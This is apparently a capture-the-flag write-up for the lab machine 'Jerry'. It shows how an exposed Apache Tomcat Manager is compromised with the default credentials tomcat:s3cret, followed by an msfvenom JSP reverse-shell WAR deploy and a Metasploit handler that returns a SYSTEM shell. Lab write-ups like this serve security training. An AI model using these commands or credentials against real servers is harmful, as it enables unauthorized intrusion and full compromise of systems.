# Jerry

![Jerry](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Windows (Server 2012 R2) |
| **Difficulty** | Easy |
| **IP** | 10.129.136.9 |
| **Date** | 2026-12-02 |

The only open port runs Apache Tomcat 7.0.88. The Tomcat Manager is reachable with the well-known default credentials `tomcat:s3cret`, which allows deploying a WAR application. Uploading a malicious WAR reverse shell yields code execution, and because Tomcat runs as `nt authority\system`, that shell is already SYSTEM — both flags are read directly, with no privilege escalation needed.

> **Attack path:** Tomcat Manager default creds (`tomcat:s3cret`) → malicious WAR deploy → reverse shell as `nt authority\system`

## Enumeration

Full TCP port scan, then a service and script scan on the single open port:

```bash
nmap -sS --open -Pn -p- -T5 10.129.136.9
nmap -sVC --open -Pn -p 8080 -T5 10.129.136.9
```

![nmap scans](images/nmap.jpg)

| Port | Service | Version |
|------|---------|---------|
| 8080 | HTTP | Apache Tomcat/Coyote JSP engine 1.1 (Tomcat 7.0.88) |

### Web (port 8080)

The port serves the default Apache Tomcat landing page.

![Tomcat landing page](images/tomcat-landing.jpg)

Directory brute-forcing reveals the standard Tomcat applications, including the `/manager` interface:

```bash
gobuster dir -u http://10.129.136.9:8080 -w /usr/share/wordlists/dirb/big.txt
```

![gobuster results](images/gobuster.jpg)

## Exploitation / Foothold

### Default Tomcat Manager credentials

`/manager` is protected by HTTP Basic Auth. Tomcat ships with several well-known default accounts, and `tomcat:s3cret` (a commented-out example in `tomcat-users.xml`) is a common leftover.

![Common default Tomcat credentials](images/default-creds.jpg)

Those credentials authenticate successfully:

![Logging in as tomcat:s3cret](images/manager-login.jpg)

The Tomcat Web Application Manager loads, and its **Deploy** section allows uploading and deploying an arbitrary WAR file:

![Tomcat Web Application Manager](images/manager-app.jpg)

### Malicious WAR reverse shell

A JSP reverse-shell payload is packaged as a WAR with msfvenom:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.15.165 LPORT=5454 -f war -o shell.war
```

![Crafting the WAR payload](images/msfvenom.jpg)

The WAR is deployed through the Manager, and a Metasploit `multi/handler` catches the connection:

```
use exploit/multi/handler
set payload java/jsp_shell_reverse_tcp
set lhost 10.10.15.165
set lport 5454
run
```

Triggering the deployed app returns a shell running as **`nt authority\system`**:

![SYSTEM shell via the deployed WAR](images/shell-system.jpg)

## Flags

Because the Tomcat service already runs as SYSTEM, no privilege escalation is required. Both flags live in the same folder on the Administrator desktop:

```cmd
cd C:\Users\Administrator\Desktop\flags
type *
```

![Both flags on the Administrator desktop](images/flags-evidence.jpg)

| Flag | Location |
|------|----------|
| User | `C:\Users\Administrator\Desktop\flags\user.txt` |
| Root | `C:\Users\Administrator\Desktop\flags\root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **Default credentials:** the Tomcat Manager should never be exposed with shipped or example accounts. `tomcat:s3cret` is one of the first pairs to try against any Tomcat install.
- **WAR deployment = RCE:** access to the Manager app is effectively remote code execution, since any WAR can be deployed and executed.
- **Service account matters:** Tomcat was running as SYSTEM, so foothold and full compromise were the same step. Run application servers under a low-privilege, dedicated account.
